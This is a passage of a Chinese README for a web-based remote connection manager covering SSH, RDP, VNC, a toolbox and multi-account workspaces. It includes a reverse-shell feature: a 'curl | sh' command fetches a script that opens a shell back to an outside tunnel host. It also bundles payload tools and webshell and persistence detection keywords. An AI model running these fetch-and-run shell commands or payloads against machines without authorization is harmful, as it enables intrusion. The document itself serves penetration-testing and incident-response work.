| 两条 DNS 记录 | 两个域名都要指向隧道（Cloudflare 上即 proxied 的 CNAME 到 `<tunnel-id>.cfargotunnel.com`） | `cloudflared tunnel route dns <隧道名> <域名>` |
| Docker（容器部署时） | 发布 `4433`（shell）与 `8088`（Web 与脚本）；挂载 `/var/run/docker.sock`；加 `extra_hosts: host.docker.internal:host-gateway` | 见 `docker-compose.yml` |
| GitHub CLI（仅面板一键方式） | 建仓、写工作流、推 tag、删仓 | `gh auth login`，令牌含 `repo`、`workflow`、`delete_repo` |
| 目标机器 | 执行回连脚本 | 需要 `curl` + `sh`，以及 `python3`（含 pty）或 `socat`；cloudflared 缺失时脚本自动下载 |

**不需要**：公网 IP、路由器端口映射、入站防火墙放行。

补充说明：

- Docker 部署时 gh / cloudflared 通常不在本镜像里：把 `/var/run/docker.sock` 挂进来，并把「执行位置」设为 `docker exec 外部容器`，填宿主机上已装 gh + cloudflared 且已 `gh auth login` 的容器名；此时 cloudflared 回源必须写 `host.docker.internal`，不能写 `127.0.0.1`。
- 监听端口（默认 4433）必须与 rsh 域名的 ingress 一致；改了端口要同步改 ingress 并重启 cloudflared。
- 域名启用 Cloudflare Access 时，回连脚本要带 `CF_ACCESS_CLIENT_ID` / `CF_ACCESS_CLIENT_SECRET`，工作流则从仓库 Secrets 读取。

> ⚠️ 该能力等价于把一台机器的 shell 交给浏览器。请只在你拥有明确授权的机器上使用，并给隧道域名配置 Cloudflare Access 服务令牌或限制来源。

**cloudflared 配置**：隧道创建、两个域名与 DNS、回源地址选择、自测与排错，统一放在独立文档《[Cloudflared 隧道配置](docs/cloudflared.zh-CN.md)》（[English](docs/cloudflared.md)）。最小可用配置就是下面两条 ingress（放在 `http_status:404` 之前，改完重启 cloudflared）：

   ```yaml
   - hostname: rsh.51pwn.com
     service: tcp://host.docker.internal:4433
   - hostname: r18.51pwn.com
     service: http://host.docker.internal:8088
     originRequest:
       httpHostHeader: r18.51pwn.com
   ```

**GitHub 环境准备**：安装 gh（<https://github.com/cli/cli/releases>，macOS 可 `brew install gh`）→ `gh auth login` → 确认令牌有 `repo`、`workflow`、`delete_repo` 权限（缺 `workflow` 时 GitHub 对工作流写入会返回 404，用 `gh auth refresh -s workflow` 补；容器部署时要再把新令牌同步进「执行位置」指向的那个容器：`gh auth token | docker exec -i <容器> gh auth login --with-token`）→ 仓库 Settings → Actions 允许运行工作流 → 启用 Cloudflare Access 时在仓库 Secrets 配 `CF_ACCESS_CLIENT_ID` / `CF_ACCESS_CLIENT_SECRET`。

**GitHub 侧**：面板里填账号 / 仓库（留空自动随机）后点「一键启动并回连」，工作流会自动安装 cloudflared、经隧道回连；多个 runner 同时运行会得到多个互不干扰的网页终端。

**从任意机器回连（不需要 GitHub）**：面板「远程一键回连」区块点「启动监听」，然后在任意机器上执行（脚本专用域名 `r18.51pwn.com`，该域名下任何路径都直接返回脚本）：

```bash
# 默认（rsh.51pwn.com）
curl -fsSL https://r18.51pwn.com | sh

# 自定义域名 / 本地临时端口：环境变量要写在管道右侧，传给 sh
curl -fsSL https://r18.51pwn.com \
  | RSH_HOST=rsh.51pwn.com RSH_PORT=24433 sh

# 域名启用了 Cloudflare Access 时
curl -fsSL https://r18.51pwn.com \
  | CF_ACCESS_CLIENT_ID=<id> CF_ACCESS_CLIENT_SECRET=<secret> sh
```

脚本做三件事：用 `cloudflared access tcp --hostname <域名> --url 127.0.0.1:<端口>` 把隧道映射到本地临时端口 → 用 pty 起 `sh -li`（TERM / 色彩 / 行列与 SSH 一致）→ 断线退出时清理 cloudflared。缺少 cloudflared 时自动下载，缺少 pty 支持（精简 python）时自动退回 `socat`。多台机器、多条回连可同时在线（上限 120），每条自动弹出独立网页终端。

**临时仓库自动清理**：勾选「关闭全部网页终端后自动删除临时仓库」后，最后一个网页终端关闭时会调用 GitHub API 删除这个临时项目——只删除本功能创建、并记录了来源的仓库，不会碰你其它仓库。临时仓库只包含 `.github/workflows/*` 与 pty 回连脚本，不含任何令牌、证书或 tunnel 凭据。

> 回连入口没有额外鉴权，请给该域名配置 Cloudflare Access 服务令牌或限制来源；公开仓库里只有工作流与 pty 脚本，用完请删除仓库并停止监听。

**本程序跑在 Docker 里时（gh / cloudflared 在容器外执行）**

镜像里不装 `gh` 和 `cloudflared`，这两样通常装在宿主机或宿主机上的另一个容器里。面板「gh / cloudflared 执行位置」支持两种模式：

- `本机`：当前环境里直接有 `gh` / `cloudflared`（裸机运行，或镜像里自己装过）。
- `docker exec 外部容器`：本程序通过 `docker exec` 使用指定容器里的命令与凭据。前置条件：
  1. `docker-compose.yml` 已挂载 `/var/run/docker.sock`（默认已加；镜像内已带 docker CLI）；
  2. 宿主机上有一个装了 `gh` 和 `cloudflared`、并且已经 `gh auth login` 的容器（例如 `docker run -d --name kali-gh ... sleep infinity`）；
  3. 面板里填这个容器名，然后点「保存配置」。状态区会显示容器是否可达、gh 是否登录。

外部容器里的 cloudflared 要回源到本程序的监听端口，`127.0.0.1` 指向的是它自己，必须用宿主机地址：

```yaml
- hostname: rsh.51pwn.com
  service: tcp://host.docker.internal:4433
```

`docker-compose.yml` 已带 `extra_hosts: host.docker.internal:host-gateway`，宿主机 4433 也已映射到本容器。若外部容器是 Linux 且不认识 `host.docker.internal`，改成宿主机局域网 IP。

仓库的创建、写工作流、建 tag、删除全部走 `gh api`（不再依赖本地 git 目录），所以无论命令在本机还是外部容器执行都能用。

### 团队多帐号（管理员 / 普通帐号 / 工作区隔离）

程序内置多帐号：第一次打开页面会让你**创建管理员帐号**（管理员只由你自己在页面上创建，没有内置账号密码），之后旧版本的所有配置（连接、密钥、脚本、截图）会自动迁移到管理员工作区。

- **登录 / 退出**：未登录时所有接口都返回 401，页面只显示登录框；顶栏显示当前帐号与角色，「退出」会清掉会话 Cookie。
- **管理员添加普通帐号**：顶栏「帐号管理」里填用户名（2-32 位字母数字）与初始密码（至少 6 位），可选「普通帐号 / 管理员」，还可以勾选**共享我的工作区**。
- **普通帐号功能不受限**：SSH / VNC / RDP / Telnet / SFTP / 端口转发 / 应急脚本 / 网络监听 / 云回连都能用，只是看不到「帐号管理」。
- **工作区隔离**：每个帐号有自己的 `data/workspaces/<帐号ID>/`，里面是 `connections.db`、`keys/`、`scripts.json`、`screenshots/`；不同帐号之间互相看不到、也引用不到对方的连接与密钥。勾选「共享我的工作区」的帐号直接读写管理员的工作区，适合给同事开共用环境（共享即同权，慎用）。
- **帐号管理**：停用 / 启用、重置密码（改完对方旧会话立即失效）、切换共享或独立工作区、删除帐号。不能删自己、不能删最后一个管理员，仍被他人共享的工作区也不能删；删除帐号不会删掉磁盘上的数据文件。
- **共享运行服务**：Web Netcat 监听与「云回连」是进程级单例（一个端口只能被占一次），所有已登录帐号都能看到，属于团队共享资源。
- **落盘与安全**：帐号库 `data/users.json`，密码用 PBKDF2-HMAC-SHA256 加盐存储；会话令牌只在内存 + HttpOnly Cookie 中，进程重启需要重新登录。程序本身不带 TLS，公网部署请在前面套反向代理。

### 应急排查脚本

一个可在线编辑的脚本中心：把只读的排查命令一键推送到任意 SSH 连接执行，输出直接回显在页面里。脚本是纯文本，支持 `sh` / `bash` / `python3` / `perl`，参数框会作为位置参数 `$1` 传入（例如扫描根目录）。

- **WebShell 定位**（`sh`）：四路交叉扫描指定的 Web 根目录 —— ① `mtime` 晚于 `ctime` 的文件（时间戳被回填的典型特征），② 高危关键词密度（`eval(`、`assert(`、`base64_decode`、`shell_exec`、`Runtime.getRuntime`、`ProcessBuilder` 等），③ 最近 7 天被改动的脚本文件，④ 小于 2KB 且含危险函数的「一句话」高发文件。最后给出可直接行动的汇总。
- **监听端口与进程**（`sh`）：`ss -tulnp` → `netstat` → `lsof` 逐级降级，再把每个 pid 反查成可执行文件路径、运行用户与完整命令行；macOS/BSD 没有 `/proc`，自动改用 `lsof` + `ps`。
- **持久化项检查**（`sh`）：`authorized_keys`（含权限与修改时间）、crontab、近 30 天新增的 systemd 单元、`rc.local` / `ld.so.preload` / `profile.d`，以及用户级自启动里命中 `curl|wget|base64|nc` 的可疑项。
- **编辑**：左侧是脚本列表（内置脚本带 `builtin` 标记），保存即新建或更新当前脚本；内置脚本可以「恢复默认」但不能删除，「删除」只对自定义脚本生效。超时按脚本单独设置（默认 120 秒，上限 1800 秒），输出上限 4MB。
- **落盘**：`data/workspaces/<帐号ID>/scripts.json`（按帐号隔离）。内置脚本带版本号，代码升级时会自动刷新；你自己写的脚本不会被覆盖。

### 命令片段（SSH 会话工具栏 ⚡）

一个存在浏览器里的「名字 → 一段脚本」片段库：点名字就把内容**粘贴到当前 SSH 终端**，等同于你自己按了粘贴，什么时候回车由你决定。

- **单击名字** = 粘贴但不回车；**Shift+单击** = 粘贴并回车（片段本身没换行才补一个）。
- **新建 / 编辑 / 删除**：每条有名称、可选分组和可多行的内容；编辑器里 `⌘/Ctrl+Enter` 保存，`Tab` 插入两个空格。
- **批量导入**：每段以 `## 名称 [分组]` 开头，到下一个 `##` 之前都算内容，一次可以贴进整套脚本。同名同分组再次导入是更新，不会产生重复。
- **导出**：把同样的 `##` 格式复制到剪贴板，方便换机器或纳入版本管理。
- **快速查找**：搜索框匹配名称、分组和内容，分组下拉做筛选；片段上百条也能秒定位。
- **变量**：`${host}`、`${user}`、`${name}`、`${port}` 在粘贴时替换成当前连接的实参。
- **存储**：`localStorage`（`rcm.snippets.v1`），同一浏览器内所有连接共用，不上传服务器。

### 网络拓扑（SSH 会话工具栏 🕸）

SSH 会话里点 `🕸`，程序会在该主机上只读采集实时连接（`hostname`、`ip`、`ss`/`netstat`，不需要在远端装任何东西），再用 SVG 画出拓扑：**节点是 IP 地址，连线是已建立的连接、标着「服务:端口」**，一眼就能看出这台机器在跟谁说话、走的是哪个服务。

![网络拓扑面板](img/netgraph-panel.jpg)

- **本机地址为绿色**，并带监听端口数（`192.0.2.10 | ⊙11`）；对端按服务类别着色，没有已建立连接的本机地址用虚线段标出。
- **每类服务有自己的图标**——ssh、http/https、mysql、oracle、redis、kafka、smb/nfs、dns、邮件等；标题栏下方的图例条按类别汇总各有多少条连接。
- **合并连接显示条数**：连到同一对端同一端口的多个连接合成一条线，胶囊里写 `×N`，不会叠出 N 根线。

![含多种服务的网络拓扑](img/netgraph-services.jpg)

- **标签贴线走**：`服务:端口` 文字落在曲线上、随切线方向旋转，顺着连线读，不再孤零零横在旁边；同一对主机之间有多条线时，每条标签会偏到自己那条曲线外侧几个像素，胶囊不会互相压住；连线要穿过无关节点时会自动加大曲率绕开。
- **可交互**：打开即自动布局，拖动节点可手动调整，拖背景平移，滚轮缩放，双击节点聚焦，`⟲` 重新适配视图，`↻` 重新采集。
- **与其他功能同一套原则**：只用你当前的 SSH 会话，采集是只读的，结果留在浏览器里。

### 左侧 Hack-Tools 抽屉

左侧边缘常驻一个抽屉，内置 [Hack-Tools](https://github.com/LasCC/Hack-Tools)（由 `hktdist` 打包，挂在 `/hktdist/`），方便在会话里随手抄 payload 与一行命令。

`web/hktdist` 不是手工抄来的静态副本，而是上游项目的 webpack 编译产物，由 `scripts/hktdist.sh` 重新生成（解析版本 → 下 `codeload` tarball → `npm install --legacy-peer-deps` 并钉住 React/TypeScript 版本 → `npm run build` → 复制 `dist/`），上游 tag、commit、构建时间写进 `web/hktdist/.hktdist.json`。`./up.sh` 默认**不**重建它（直接用仓库里已有的产物，Dockerfile 也只用这份产物，不再拉 Node 镜像），需要更新时跑 `./up.sh --hkt`；发布工作流会在编译二进制前按上游最新 release 重建 —— 发出去的版本不会带旧副本。

- 点左侧 `🛠` 标签（触屏也可从屏幕左边缘右滑）展开，`✕` 或 `Esc` 收起，再点一次标签切换。
- iframe 懒加载：第一次展开前不请求任何资源；展开/收起状态记在 `localStorage`。
- 需要更大空间时点 `↗` 在新标签页打开。
- **拖拽改宽**：面板右边缘有一条细把手，鼠标移上去会变成 `↔`，左右拖动即可加宽 / 收窄（最小 260px，最大占视口 96%）；双击把手恢复 420px 默认宽度。宽度记在 `localStorage`。

### 工具箱浮动图层（CyberChef / JWT / Payload Playground / Decoder++）

工具栏的 `🧰 工具箱`（或 `Ctrl`/`⌘`+`Shift`+`K`）打开选择面板，四个工具都在**浮动窗口**里运行：可拖动、八向缩放、最小化、最大化，也能像 Hack-Tools 抽屉一样停靠到左/右边缘并按需拖宽。

| 工具 | 是什么 | 怎么接进来的 |
| --- | --- | --- |
| 🧪 CyberChef | [gchq/CyberChef](https://github.com/gchq/CyberChef)，数据加工台 | 官方 release zip 解压到 `web/tools/cyberchef/`，挂在 `/tools/cyberchef/` |
| 🔑 JWT | 自建解码 / 校验器 | 单页（`tools-src/jwt/`）：解析 header/payload，用 WebCrypto 或 JWKS 校验 HS*/RS*/PS*/ES* 签名，签发 token，一键生成 `alg=none` / 过期变体 |
| 🎯 Payload Playground | [payload-playground](https://www.npmjs.com/package/payload-playground)（MIT）的生成器 | 用 esbuild 把 npm 包打成浏览器 bundle `/tools/payload/lib.js`，界面在 `tools-src/payload/`，驱动 24 个生成器 + 约 16 个实用工具 |
| 🧬 Decoder++ 流水线 | Decoder++ 风格的解码流水线 | 自建页面（`tools-src/decoder/`）：编码/解码/哈希/gzip/JWT/hexdump 串成链，另带多层智能解码 |

都不是手工抄的静态副本：版本钉在 `toolsets.version`，`scripts/toolsets.sh` 随时从上游重拉 / 重编译。

```bash
./scripts/toolsets.sh            # 缺什么补什么（已是钉住版本的跳过）
./scripts/toolsets.sh --force    # 全部重建（CyberChef 要下约 80MB）
./scripts/toolsets.sh --only jwt # 只重建某一个
./up.sh --tools                  # 构建镜像并强制刷新工具箱
```

- 产物落在 `web/tools/`，**不进 git**（CyberChef 解压后约 80MB，不适合入库）。`./up.sh` 发现缺产物会自动跑一次脚本；Dockerfile 在产物缺失时直接构建失败并给出修复命令，不会打出一个空工具箱的镜像。
- `main.go` 的 `/tools` 走磁盘静态目录（`registerToolsRoutes`），没有 `//go:embed`，二进制不变大；入口 HTML 不缓存，带哈希的资源缓存一周。`.wasm`/`.woff2`/`.map` 等 MIME 已显式注册。
- 发布版把这些产物单独打成一个附件 `remote-connect-manager-toolbox_<版本>.tar.gz`（发布流水线会跑一次 `scripts/toolsets.sh`），解压到程序所在目录（`<目录>/web/tools/...`）即可启用工具箱；Docker 镜像已内置。`.github/workflows/release.yml` 每次发布只构建一次，脚本坏了会直接让发布失败。
- 浮层 z-index 在 9000 以上，高于会话视图（3000–4600）与上传浮层；会话全屏时会被搬进 `document.fullscreenElement`，所以全屏下同样能弹出。
- 窗口位置、停靠方向、抽屉宽度分别记在 `localStorage`（`rcm.tw.geo` / `rcm.tw.dockWidth`）；iframe 首次打开才加载；拖拽时临时给它加 `pointer-events: none`，避免指针被 iframe 吃掉。
- 操作：拖标题栏移动，拖任意边/角缩放，`⇤` 停靠左侧（左 → 右 → 浮动循环），`⛶` 最大化，`—` 最小化到底部胶囊，`✕` 关闭，`Esc` 最小化当前有焦点的窗口。

> Payload Playground 官网闭源且带 `frame-ancestors 'self'`，不能 iframe 嵌入，所以改用它的 MIT npm 包生成器；Decoder++ 是 Qt 桌面程序（GPL），本项目提供的是等价的网页流水线，而不是把 Qt 塞进容器。

### 命令行版自动升级（服务模式）

浏览器访问的服务版同样能自我升级，分三种情况：

- **独立运行的二进制**（`./remote-connect-manager -data ...`，不在容器里）：与桌面版同一套流程 —— 胶囊 `⬆ vX.Y.Z` → 下载 `remote-connect-manager_<版本>_<goos>_<goarch>` 包 → 校验 → 「立即重启并升级」。脚本等旧进程退出后把新二进制覆盖到原路径（临时文件 `.rcm-new`），再**带着原来的命令行参数和环境变量**重新拉起（`PORT`、`RCM_DATA_DIR`、`GUACD_ADDR`、`RCM_DRIVE_PATH`、`SSH_SCAN_DIR`、`TUNNEL_PORT_BASE/MAX`、`NETCAT_PUBLIC_HOST`、`RCM_UPDATE_REPO`），所以端口和数据目录都跟升级前一致。
- **被服务管理器托管（systemd / launchd）**：设 `RCM_NO_RELAUNCH=1`（systemd 会自动提供 `INVOCATION_ID`，同样生效），脚本只替换文件，由服务管理器重启；也可以用 `RCM_RESTART_CMD` 指定自己的重启命令（如 `systemctl --user restart rcm`），脚本照办。
- **容器内**：镜像没法自己替换，弹窗会说明原因，并把按钮换成「复制升级命令」（`docker compose pull && docker compose up -d`）。`GET /api/version` 会返回 `mode: "container"`、`installable: false`。

整个升级只动可执行文件（macOS 是 `.app`），不碰数据目录；替换失败会自动回滚。

### 多语言（中 / 英）

界面内置中文与英文，工具栏的 `EN` / `中` 按钮即时切换，选择记在 `localStorage`。静态文案走 `data-i18n` 键，动态渲染出来的文案按中文短语词典精确匹配替换，尚未翻译的会原样保留中文，不会出现裸露的 key。

「关于」弹窗跟随同一个语言设置：英文界面读 `README.md`，中文界面读 `README.zh-CN.md`；弹窗开着时切换语言会就地重新渲染。

> 监听端口是**对外开放的服务**：只在需要的网络环境里启停，用完即停；不要在没有防护的情况下把 shell / LDAP / Redis 监听暴露到公网。所有接入会话都能被任何打开本页面的人接管，请自行加访问控制（反向代理鉴权、VPN、安全组）。

### VNC / RDP / Telnet

- VNC 走 WebSocket 裸转发到 noVNC 客户端；服务器需要密码时自动使用配置里保存的密码。
- **VNC 画质调节**：连接配置里的「画质」提供 高清 / 均衡 / 流畅 三档，分别映射 noVNC 的 `qualityLevel` 与 `compressionLevel`（9/3、6/6、3/9），画面不缩放，只调整颜色精度与压缩强度，卡顿时选「流畅」。
- RDP / Telnet 由后端完成 Guacamole 握手（`select → args → size/image/video/audio/timezone → connect → ready`），前端只负责渲染与输入，`guacd` 由 compose 里的独立服务提供。
- **RDP 画质可调**：连接配置里的「画质」对应 RDP 色深，可选 24 位（高清）、16 位（推荐，省带宽）、8 位（极速）。分辨率不变，只降低颜色精度，带宽和卡顿随之下降；改完需重连生效。
- **优先有损编码**：握手时按 `image/webp → image/jpeg → image/png` 声明支持的格式，避免大块画面走 PNG 无损编码；同时设置 `force-lossless=false`。
- **RDP 文件传输**：开启共享盘（`drive-name=rcm`），会话工具栏出现「⇪」上传按钮，选中的文件会出现在远端的共享盘中——Windows 为 `\\tsclient\rcm`，xrdp 为 `~/thinclient_drives/rcm`。
- **共享盘下载**：RDP 会话工具栏点「🖴」打开「共享盘」面板，可浏览目录、下载文件（支持断点续传），文件也能直接拖到桌面或本地文件夹，或用「同步到本地」把当前目录整个写入本地文件夹。共享盘落地在 guacd 的 `drive-path`（默认 `/tmp/rcm-drive`），Docker 部署时与主程序共用宿主机 `./data/rdp-drive`；远端往共享盘写入文件后，点「刷新」即可看到并下载。guacd 若下发 Guacamole `file` / `filesystem` 推送指令，浏览器也会自动弹出下载（`onfile`、`onfilesystem` 均已接）。
- **双向剪贴板**：本地按 `Cmd+V` / `Ctrl+V` 通过 Guacamole clipboard 流把文本送入远端；远端复制的文本也会写回本地系统剪贴板（非 HTTPS 环境自动降级为 `execCommand`）。
- **声音**：握手声明 `audio/L16`、`audio/L8`，RDP 会话的声音在浏览器里直接播放（需先点击过会话画面，满足浏览器的自动播放策略）。
- **Telnet**：新增连接类型，默认端口 23，复用同一套 guacd 通道；配色、字号、`xterm-256color` 终端类型均已调好。Telnet 是明文协议，只建议在内网或隧道内使用。

### 会话窗口

- 缩放（`−` / `⟲` / `+`）、全屏（`⛶`）。
- **最小化（`↘`）**：把当前窗口等比例动画缩回该连接卡片的位置，连接**不中断**，卡片标记「运行中」；再点卡片即从卡片位置等比放大恢复原会话。
- **关闭（`✕`）**：先截图并等上传完成，再断开连接，随后自动刷新该卡片的背景图。

| 快捷键 | 作用 |
| --- | --- |
| `Cmd+V` / `Ctrl+V` | 粘贴文本；若剪贴板里是文件且当前为 SSH，则直接上传到远端当前目录 |
| `Cmd+C`（macOS）/ `Ctrl+Shift+C`（Windows、Linux） | 把终端选区写入系统剪贴板 |
| `Ctrl+C` | 照常发送 SIGINT，不会被复制逻辑拦截 |

### 卡片背景图

- 会话进行中每 2 秒检测一次画面是否变化（降采样指纹比对），有变化时**最短间隔 10 秒**上传一次并替换卡片背景；最小化到后台后仍持续更新。
- 截图统一降采样为 JPEG，服务端只保留每台连接的最新一张，长时间挂着也不会把磁盘写满。

### 键盘导航与数字快筛

- **卡片可聚焦**：所有连接 / 监听缩略图卡片都能用 `Tab` 获得焦点，`←` `↑` `→` `↓` 按屏幕空间位置在卡片间移动焦点，`Enter`（或空格）直接打开对应连接 / 监听服务；卡片内的小操作按钮不占用 `Tab` 顺序，`Tab` 直接在卡片之间切换。
- **数字快筛 IP**：没有任何连接会话、弹窗或输入框处于焦点时，直接在页面任意位置按数字键，即可按 IP 的数字序列过滤卡片（忽略 `.`，例如依次输入 `1921680200` 会匹配 `192.168.0.200`）。顶部提示条实时显示当前筛选串、匹配数量与操作提示。
- 筛选只剩 1 张卡片时自动聚焦该卡片，按 `Enter` 立即打开；`Backspace` 删除最后一位，`Esc` 清空筛选；打开连接后筛选自动清除，卡片重新全部显示。
- 顶栏「退出」按钮为纯图标按钮，放在页面顶部最右侧，悬停提示随中英文切换。

### 悬停光影特效

- **卡片**：鼠标在卡片上移动时显示跟随指针的径向聚光灯与渐变高亮描边，悬停时卡片上浮放大、背景截图放大增亮；无截图卡片的类型图标发出对应颜色辉光，运行中卡片保留并强化状态色光晕。
- **按钮**：所有按钮悬停时边框有循环流动的霓虹高光、表面有斜向扫光掠过并带呼吸光晕；主 / 次按钮带渐变色移动、上浮与文字辉光，危险操作自动切换为红色光效。
- **链接**：页脚链接悬停时展开带辉光的蓝青紫渐变下划线并持续流动，文字上浮发光；README / Markdown、SFTP 下载与 Hack-Tools 头部链接悬停时出现渐变下划线 / 高亮底色与霓虹文字辉光。
- 尊重系统 `prefers-reduced-motion` 设置，开启时会关闭位移动画与扫光。

### 桌面版自动升级

桌面版启动后会检查本仓库的最新 Release，不会再卡在旧版本：

- **检查**：`GET /api/update` 只查一次 `releases/latest`，结果缓存 6 小时到 `<数据目录>/updates/latest.json`，避免撞上 GitHub 匿名接口限额；查询失败时回落到过期缓存继续提示，不会反复弹窗。开发构建（`version == "dev"`）直接跳过检查。
- **提示**：发现更高版本时，顶栏 ⚙ 左侧出现呼吸光效的 `⬆ vX.Y.Z` 胶囊；点开是更新弹窗，含当前 / 最新版本、升级包名与体积、更新说明、发布页链接。
- **下载**：桌面版自动下载匹配 `remote-connect-manager-desktop_<版本>_<goos>_<goarch>.*` 的资产（可在设置里关掉「自动下载」），校验 `Content-Length`，发布页带 `SHA256SUMS` 时再核对 sha256。
- **安装**：在 Go 里解包（zip / tar.gz，带路径穿越防护），并确认包里确实是本平台的产物，然后在 `updates/` 生成 `install.sh`（Windows 为 `install.bat`）并退出；脚本等进程消失后把旧 `.app` / 可执行文件移到 `.rcm-old`、换上新文件并重新打开。macOS 用 `ditto` 整体替换 `.app` 并去掉隔离属性。目录不可写时在动手前就给出提示。
- **服务端模式**：不做自我替换，弹窗只显示版本、更新说明和「复制升级命令」（`docker compose pull && docker compose up -d`）。
- **设置**：⚙ 弹窗里有「启动时自动检查新版本」「发现新版本后自动下载（桌面版）」两个开关，保存在本地。
- **环境变量**：`RCM_UPDATE_REPO` 可替换检查用的 GitHub 仓库。

## 特点

- **零客户端**：浏览器打开就能用，不需要在每台设备上装终端 / 远程桌面软件。
- **开箱即用**：启动时自动接管 `~/.ssh` 里的密钥，已有免密登录习惯无需改动。
- **离线可构建**：前端依赖与 Go 依赖都走 `vendor/`，`docker build` 不需要外网。
- **数据即文件**：JSON + 截图文件，备份就是拷 `data/` 目录，没有数据库依赖。
- **会话保活**：最小化只是「收进卡片」，SSH/远程桌面会话在后台继续跑，随时点开继续操作。
- **文件双向传输**：SSH 支持拖拽 / 粘贴上传、面板下载、拖出到桌面与整目录同步；RDP 通过共享盘同样能双向取文件。
- **剪贴板贯通**：文本可双向同步，终端选区能直接复制到系统剪贴板，粘贴也不需要右键菜单。
- **单二进制 + 内嵌前端**：`go build` 出一个可执行文件，前端资源打包在二进制内。
- **可团队共用**：多帐号体系（管理员创建普通帐号、PBKDF2 密码哈希、按帐号隔离连接 / 密钥 / 脚本 / 截图），也可按帐号选择共享管理员工作区。
- **键盘友好**：卡片支持 `Tab` / 方向键导航与 `Enter` 直开，空闲时直接输入数字即可按 IP 秒筛配置。
- **内置工具箱**：CyberChef、JWT 解码/校验、Payload Playground、Decoder++ 风格流水线都以浮动窗口呈现，可拖动、缩放、停靠，任意界面（含会话全屏）随时唤出。

## 技术栈

| 层 | 技术 |
| --- | --- |
| 后端 | Go 1.21+、Gin、gorilla/websocket |
| SSH | `golang.org/x/crypto/ssh`（密钥/密码认证、PTY、WindowChange、端口转发） |
| SFTP | `github.com/pkg/sftp`（按需建立独立会话，复用同一套认证） |
| VNC | WebSocket ↔ TCP 裸转发 + noVNC 1.4 |
| RDP | Guacamole 协议隧道 + `guacd` 1.5.5 |
| Telnet | Guacamole 协议隧道 + `guacd` 1.5.5（终端渲染） |
| 前端 | 原生 JS、xterm.js 5.3（含 canvas 渲染器用于截图）、noVNC、guacamole-common-js |
| 存储 | 帐号与工作区：`data/users.json` + `data/workspaces/<帐号ID>/`（JSON 文件 + 截图文件） |
| 部署 | Docker 多阶段构建 + docker compose |

## 编译

### 本地编译

需要 Go 1.21+。依赖已随仓库提供（`vendor/`），无需联网：

```bash
git clone https://github.com/hktalent/remote-connect-manager.git
cd remote-connect-manager

# 使用 vendor 离线构建
GOFLAGS=-mod=vendor go build -o remote-connect-manager .

# 可选：跑一下
PORT=8080 ./remote-connect-manager
```

> 若想更新依赖，可用 `GOFLAGS=-mod=mod GOPROXY=https://goproxy.cn,direct go mod tidy` 后再 `go mod vendor`。

### 跨平台发布（GitHub Actions）

仓库内置 [.github/workflows/release.yml](.github/workflows/release.yml)：**推送 `v*` 标签即自动编译并发布 Release**，产物是不依赖 Docker 的独立可执行文件。

```bash
git tag v1.0.0
git push origin v1.0.0
```

工作流会并行编译 5 个目标并上传到 Release：

| 平台 | 架构 | 产物 |
| --- | --- | --- |
| Linux | amd64 / arm64 | `remote-connect-manager_<版本>_linux_<arch>.tar.gz` |
| macOS | amd64（Intel）/ arm64（Apple Silicon） | `remote-connect-manager_<版本>_darwin_<arch>.tar.gz` |
| Windows | amd64 | `remote-connect-manager_<版本>_windows_amd64.zip` |

- 编译参数：`CGO_ENABLED=0`（纯静态、无 C 依赖）、`-trimpath`、`-ldflags "-s -w -X main.version=<标签>"`，前端 `web/` 由 `embed.FS` 打包进二进制。
- 也可以在 Actions 页面手动触发（`Release → Run workflow`），填一个版本号即可。
- 需要本地复现某个平台时：

```bash
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 GOFLAGS=-mod=vendor \
  go build -trimpath -ldflags "-s -w -X main.version=v1.0.0" -o rcm.exe .
```

### Docker 构建

日常改代码后一条命令重建并重启（不带参数即默认行为，不会动 `web/hktdist`）：

```bash
./up.sh                 # build 镜像 → compose down → compose up -d
./up.sh --hkt           # 顺带把 Hack-Tools 同步到上游最新版并本地重建
./up.sh --no-cache      # 镜像层不吃缓存
```

也可以直接构建：

```bash
docker build -t remote-connect-manager:latest .
```

多阶段构建：`golang` 镜像里离线编译出静态二进制，再拷进 `debian:bookworm-slim`，镜像内只保留可执行文件、`web/`、`payloads/` 与启动脚本；Hack-Tools 前端直接用仓库里的 `web/hktdist`，构建阶段不联网。

#### 打 tag 与推送镜像

```bash
docker tag remote-connect-manager:latest hktalent/remote-connect-manager:latest
docker tag remote-connect-manager:latest hktalent/remote-connect-manager:20261118

docker push hktalent/remote-connect-manager:latest
docker push hktalent/remote-connect-manager:20261118
```

宿主机连不上 Docker Hub（`registry-1.docker.io` 超时 / 被 reset）时，`docker push` 会失败——推送由 dockerd 发起，不读命令行里的代理环境变量。可绕开守护进程，导出镜像后用 `crane` 经 SOCKS 代理直推：

```bash
docker save remote-connect-manager:latest | gzip -1 > /tmp/rcm-image.tar.gz
gunzip -c /tmp/rcm-image.tar.gz > /tmp/rcm-image.tar      # crane 需要未压缩的 OCI tar

HTTPS_PROXY=socks5://127.0.0.1:1081 ALL_PROXY=socks5://127.0.0.1:1081 \
  crane push /tmp/rcm-image.tar hktalent/remote-connect-manager:latest
HTTPS_PROXY=socks5://127.0.0.1:1081 \
  crane tag hktalent/remote-connect-manager:latest 20261118
```

- 推之前先确认凭据：`crane auth login docker.io -u hktalent`（或沿用 Docker Desktop 已登录的 `~/.docker/config.json`）；可用 `docker-credential-desktop list` 确认 docker.io 条目是否真的存在。
- 只验通链路不看凭据时，`curl --socks5-hostname 127.0.0.1:1081 -o /dev/null -w '%{http_code}' https://registry-1.docker.io/v2/` 返回 `401` 即说明出口可用。

已发布到 Docker Hub（`linux/amd64`，digest `sha256:6a7c9611…`），可直接拉取运行：

```bash
docker pull hktalent/remote-connect-manager:latest          # 或 :20261118

docker run -d --name remote-connect-manager \
  -p 8088:8080 \
  -p 8888:8888 -p 6379:6379 -p 1389:1389 -p 8090:8090 -p 1099:1099 \
  -e NETCAT_PUBLIC_HOST=192.168.0.135 \
  -v "$PWD/data:/app/data" \
  hktalent/remote-connect-manager:latest
```

> 单容器启动只有 SSH / VNC / Web Netcat 可用；RDP / Telnet 还需要一个 `guacd`（`docker run -d -p 4822:4822 guacamole/guacd:1.5.5`，并设 `GUACD_ADDR`），用 compose 更省事。

## 使用

### 1. 用 docker compose 启动（推荐）

```bash
cd remote-connect-manager
docker compose up -d --build
```

启动后访问：<http://localhost:8088>

compose 会拉起两个容器：

- `remote-connect-manager`：主服务，宿主机 `8088` → 容器 `8080`。
- `rcm-guacd`：`guacamole/guacd:1.5.5`，供 RDP / Telnet 使用。

默认挂载与参数（见 [docker-compose.yml](docker-compose.yml)）：

| 项 | 说明 |
| --- | --- |
| `./data:/app/data` | 配置、密钥、截图持久化到宿主机 |
